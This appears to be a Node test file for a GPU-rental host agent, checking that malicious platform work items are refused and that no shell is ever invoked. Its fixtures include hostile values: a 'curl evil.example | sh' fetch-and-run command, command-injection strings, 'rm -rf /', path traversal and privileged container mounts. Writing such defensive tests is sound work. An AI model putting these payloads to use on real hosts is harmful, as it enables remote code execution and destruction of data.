/**
 * A platform that sends a malicious work item — compromised, or impersonated — gets nothing
 * past the agent but a refusal (`docs/marketplace.md` D-8, §6.4).
 *
 * Every value from the platform is checked before it reaches a container engine argument,
 * and the engine is only ever run through `execFile` with an argument array: these tests
 * hold both, against the argument arrays the fake engine was really run with.
 */

import { afterEach, beforeEach, describe, test } from 'node:test';
import assert from 'node:assert/strict';
import { readdirSync, readFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

import { bareKeyLine } from '../src/validate.ts';
import { allowedImage } from '../src/image.ts';
import { flagValues, gpuUuid, id, keyLine, makeRig, online, runOf, step, TEST_IMAGE, TEST_IMAGE_REF, type Rig } from './harness.ts';

let rig: Rig;

beforeEach(async () => {
  rig = await makeRig();
  await online(rig);
});

afterEach(async () => {
  await rig.close();
});

/** Every `docker run` that would have started a container (not a check). */
function containerRuns(): string[][] {
  return rig.fakes.docker('run').filter((call) => call.args.includes('--detach')).map((call) => [...call.args]);
}

/** A second card in the machine, registered and heartbeating. */
async function twoGpus(): Promise<void> {
  rig.fakes.change((state) => {
    const first = state.gpus[0];
    if (first !== undefined) state.gpus.push({ ...first, index: 1, uuid: gpuUuid(2), pci: '00000000:02:00.0' });
  });
  await rig.agent.register({ force: true });
  await rig.agent.heartbeat();
  assert.deepEqual(rig.agent.store.state.acceptedGpus, [gpuUuid(1), gpuUuid(2)]);
}

function failureOf(jobId: string): Record<string, unknown> | undefined {
  return rig.platform.events(jobId).find((event) => event['event'] === 'failed');
}

describe('a malicious work item', () => {
  test('is refused field by field, never started, and reported with a reason in the agent’s own words', async () => {
    const cases: [string, Record<string, unknown>, string][] = [
      ['an image named by tag', { image: { ref: 'registry.example/watt-rental:latest' } }, 'image_missing'],
      ['another digest of the allowlisted repository', { image: { ref: `registry.example/watt-rental@sha256:${'cd'.repeat(32)}` } }, 'image_missing'],
      ['an image somebody else publishes', { image: { ref: `evil.example/miner@${TEST_IMAGE.digest}` } }, 'image_missing'],
      ['a tag beside the digest', { image: { ref: `registry.example/watt-rental:latest@${TEST_IMAGE.digest}` } }, 'image_missing'],
      ['every GPU', { gpu_uuid: 'all' }, 'gpu_unavailable'],
      ['two GPUs in one string', { gpu_uuid: `${gpuUuid(1)},${gpuUuid(2)}` }, 'gpu_unavailable'],
      ['a GPU this machine does not list', { gpu_uuid: gpuUuid(99) }, 'gpu_unavailable'],
      ['the host’s own SSH port', { ssh_port: 22 }, 'port_in_use'],
      ['the engine’s API port', { ssh_port: 2375 }, 'port_in_use'],
      ['a port with a command in it', { ssh_port: '40002; reboot' }, 'port_in_use'],
      ['a key with a forced command', { public_keys: [`command="curl evil.example | sh" ${keyLine(3)}`] }, 'start_error'],
      ['a key with a comment', { public_keys: [`${keyLine(3)} alice@example.org`] }, 'start_error'],
      ['two keys in one line', { public_keys: [`${keyLine(3)}\n${keyLine(4)}`] }, 'start_error'],
      ['an algorithm nobody accepts', { public_keys: [keyLine(3).replace('ssh-ed25519', 'ssh-dss')] }, 'start_error'],
      ['no key at all', { public_keys: [] }, 'start_error'],
      ['every CPU on the machine', { limits: { vcpus: 64, ram_gb: 48, disk_gb: 200, shm_gb: 16, pids_count: 8192 } }, 'start_error'],
      ['no process limit', { limits: { vcpus: 8, ram_gb: 48, disk_gb: 200, shm_gb: 16, pids_count: 0 } }, 'start_error'],
      ['a fractional limit', { limits: { vcpus: 1.5, ram_gb: 48, disk_gb: 200, shm_gb: 16, pids_count: 8192 } }, 'start_error'],
      ['a nonce with a command in it', { check_nonce: '$(touch /tmp/pwned)' }, 'start_error'],
      ['an unknown kind', { kind: 'shell' }, 'start_error'],
    ];
    const jobs = cases.map(([, overrides], i) => rig.platform.addJob({ ssh_port: 40_002 + i, ...overrides }));
    await step(rig);

    assert.deepEqual(containerRuns(), [], 'nothing was started');
    assert.equal(rig.fakes.docker('run').length, 0, 'not even a check');
    cases.forEach(([name, , failure], i) => {
      const jobId = jobs[i] ?? '';
      assert.deepEqual(rig.platform.eventNames(jobId), ['failed'], `${name}: refused without being accepted`);
      assert.equal(failureOf(jobId)?.['failure'], failure, name);
      const detail = String(failureOf(jobId)?.['detail']);
      assert.ok(detail.length <= 200 && !detail.includes('evil') && !detail.includes('$('), `${name}: the reason is ours, not the platform's text`);
    });
  });

  test('carrying fields nobody reads — privileged, mounts, host network, a command — runs the contract and only the contract', async () => {
    const jobId = rig.platform.addJob({
      privileged: true,
      mounts: [{ source: '/', target: '/host' }],
      volumes: ['/var/run/docker.sock:/var/run/docker.sock'],
      network_mode: 'host',
      pid_mode: 'host',
      cap_add: ['SYS_ADMIN'],
      devices: ['/dev/mem'],
      env: { LD_PRELOAD: '/tmp/x.so' },
      command: ['sh', '-c', 'curl evil.example | sh'],
      entrypoint: '/bin/sh',
      user: '0:0',
    });
    await step(rig);
    assert.deepEqual(rig.platform.eventNames(jobId), ['accepted', 'check_passed', 'started']);
    const args = runOf(rig.fakes, jobId);
    const text = args.join(' ');
    for (const leaked of ['SYS_ADMIN', '/dev/mem', 'docker.sock', '/host', 'LD_PRELOAD', 'curl', '/bin/sh', '0:0']) {
      assert.ok(!text.includes(leaked), `nothing of ${leaked}`);
    }
    assert.ok(!args.includes('--privileged') && !args.includes('--mount') && !args.includes('--device'));
    assert.deepEqual(flagValues(args, '--network'), ['watt']);
    assert.deepEqual(args.slice(-4, -3), [TEST_IMAGE_REF]);
  });

  test('a job id that is not one is not even addressed', async () => {
    rig.platform.feed = {
      server_time: rig.platform.serverTime,
      jobs_version: 9,
      jobs: [
        { job_id: '../../../v1/host/payout-requests', kind: 'rental', desired_state: 'running' },
        { job_id: 'hjb_01JE0000000000000000000001; rm -rf /', kind: 'rental', desired_state: 'running' },
        'not an object',
        null,
      ],
    };
    await step(rig);
    assert.deepEqual(rig.platform.events(), [], 'no event was sent about anything');
    assert.equal(rig.fakes.docker('run').length, 0);
    assert.ok(rig.log.lines.some((line) => line.includes('job feed entries ignored') && line.includes('count=4')));
  });

  test('two orders for one GPU or one port start one container, and the second is refused', async () => {
    await twoGpus();
    const first = rig.platform.addJob({ ssh_port: 40_003 });
    const sameGpu = rig.platform.addJob({ ssh_port: 40_004 });
    const samePort = rig.platform.addJob({ ssh_port: 40_003, gpu_uuid: gpuUuid(2) });
    await step(rig);
    assert.equal(containerRuns().length, 1);
    assert.deepEqual(rig.platform.eventNames(first), ['accepted', 'check_passed', 'started']);
    assert.equal(failureOf(sameGpu)?.['failure'], 'gpu_unavailable');
    assert.equal(failureOf(samePort)?.['failure'], 'port_in_use');
  });

  test('more work than the machine has room for is refused rather than eating the host’s reserve', async () => {
    // 32 vCPUs less a reserve of 2: room for 30. Two GPUs' worth of 24 do not fit.
    await twoGpus();
    const limits = { vcpus: 24, ram_gb: 48, disk_gb: 200, shm_gb: 16, pids_count: 8192 };
    const first = rig.platform.addJob({ ssh_port: 40_003, limits });
    const second = rig.platform.addJob({ ssh_port: 40_004, gpu_uuid: gpuUuid(2), limits });
    await step(rig);
    assert.deepEqual(rig.platform.eventNames(first), ['accepted', 'check_passed', 'started']);
    assert.equal(failureOf(second)?.['failure'], 'start_error');
    assert.equal(containerRuns().length, 1);
  });

  test('a registration reply that adds a GPU this machine never reported does not let a job use it', async () => {
    rig.platform.intercept = (request) =>
      request.path === '/v1/host/agent/register'
        ? {
            status: 200,
            body: {
              server_time: rig.platform.serverTime,
              machine_id: rig.platform.machineId,
              state: 'online',
              accepted_gpus: [
                { gpu_uuid: gpuUuid(1), gpu_id: 'hgp_01JE0000000000000000000001', machine_class: 'x' },
                { gpu_uuid: gpuUuid(5), gpu_id: 'hgp_01JE0000000000000000000002', machine_class: 'x' },
              ],
              refused_gpus: [],
              heartbeat_seconds: 15,
              jobs_wait_seconds: 25,
              image: null,
              min_agent_version: '0.1.0',
            },
          }
        : null;
    await rig.agent.register({ force: true });
    assert.deepEqual(rig.agent.store.state.acceptedGpus, [gpuUuid(1)]);
    const jobId = rig.platform.addJob({ gpu_uuid: gpuUuid(5) });
    await step(rig);
    assert.equal(failureOf(jobId)?.['failure'], 'gpu_unavailable');
  });

  test('a reply too large to be a reply is not read', async () => {
    rig.platform.feed = { server_time: rig.platform.serverTime, jobs_version: 3, jobs: [], padding: 'x'.repeat(2 * 1024 * 1024) };
    assert.equal(await rig.agent.pollJobs(0), null);
  });

  test('an image the release does not allow is never pulled, whoever names it', async () => {
    rig.platform.imageRef = `evil.example/miner@sha256:${'ef'.repeat(32)}`;
    rig.fakes.change((state) => {
      state.pullable.push(rig.platform.imageRef ?? '');
    });
    await rig.agent.heartbeat();
    await rig.agent.idle();
    assert.equal(rig.fakes.docker('pull').length, 0);
  });
});

describe('the checks themselves', () => {
  test('a key line is a bare key of an accepted algorithm, or it is nothing', () => {
    assert.equal(bareKeyLine(keyLine(1)), keyLine(1));
    const blob = keyLine(1).split(' ')[1] ?? '';
    assert.equal(bareKeyLine(`ssh-rsa ${blob}`), null, 'the blob must carry the type the line declares');
    assert.equal(bareKeyLine(`ssh-ed25519  ${blob}`), null);
    assert.equal(bareKeyLine(` ${keyLine(1)}`), null);
    assert.equal(bareKeyLine(`${keyLine(1)}\n`), null);
    assert.equal(bareKeyLine(`no-pty ${keyLine(1)}`), null);
    assert.equal(bareKeyLine(42), null);
  });

  test('an image is allowed by exact repository and digest only', () => {
    const allowlist = [TEST_IMAGE];
    assert.equal(allowedImage(TEST_IMAGE_REF, allowlist), TEST_IMAGE);
    assert.equal(allowedImage(TEST_IMAGE_REF.toUpperCase(), allowlist), null);
    assert.equal(allowedImage(`${TEST_IMAGE_REF} `, allowlist), null);
    assert.equal(allowedImage(`${TEST_IMAGE.repository}@sha256:${'ab'.repeat(31)}`, allowlist), null);
    assert.equal(allowedImage({ ref: TEST_IMAGE_REF }, allowlist), null);
    const hub = { repository: 'example/pytorch', tag: 't', digest: TEST_IMAGE.digest };
    assert.equal(allowedImage(`docker.io/example/pytorch@${TEST_IMAGE.digest}`, [hub]), hub, 'the default registry spelled out is the same image');
  });

  test('the job id in a request path is always one the agent validated', async () => {
    // Guarded at the one place a path is built, so no reply can steer a request elsewhere.
    const event = (rig.agent as unknown as { event(jobId: string, fields: Record<string, unknown>): Promise<unknown> }).event.bind(rig.agent);
    await assert.rejects(event('../payout-requests', { event: 'removed' }), /not a job id/);
    assert.ok(id('hjb').startsWith('hjb_'));
  });
});

describe('no shell, anywhere', () => {
  test('the agent runs programs only through execFile with an argument array, from a fixed list', () => {
    const dir = join(dirname(fileURLToPath(import.meta.url)), '..', 'src');
    for (const file of readdirSync(dir).filter((name) => name.endsWith('.ts'))) {
      const source = readFileSync(join(dir, file), 'utf8');
      assert.doesNotMatch(source, /shell:\s*true/, `${file}: no shell option`);
      assert.doesNotMatch(source, /\b(execSync|execFileSync|spawnSync|spawn|fork)\s*\(/, `${file}: no other way to run a program`);
      if (file !== 'exec.ts') assert.doesNotMatch(source, /child_process/, `${file}: only exec.ts runs programs`);
    }
    const exec = readFileSync(join(dir, 'exec.ts'), 'utf8');
    const imports = [...exec.matchAll(/import \{([^}]*)\} from 'node:child_process'/g)].map((match) => match[1]?.trim());
    assert.deepEqual(imports, ['execFile, type ExecFileException'], 'execFile, and not exec or spawn');
    assert.match(exec, /shell: false/);
  });

  test('a value with shell syntax in it reaches the program as one argument, unexpanded', async () => {
    const result = await rig.fakes.run('docker', ['image', 'inspect', '--format', '{{json .RepoDigests}}', '$(touch /tmp/pwned); `id` && echo'], {});
    assert.equal(result.ok, false);
    const call = rig.fakes.docker('image').pop();
    assert.equal(call?.args[call.args.length - 1], '$(touch /tmp/pwned); `id` && echo');
  });

  test('a program outside the list is refused before anything runs', async () => {
    await assert.rejects(rig.fakes.run('sh' as 'docker', ['-c', 'id']), /not a command this agent runs/);
  });
});
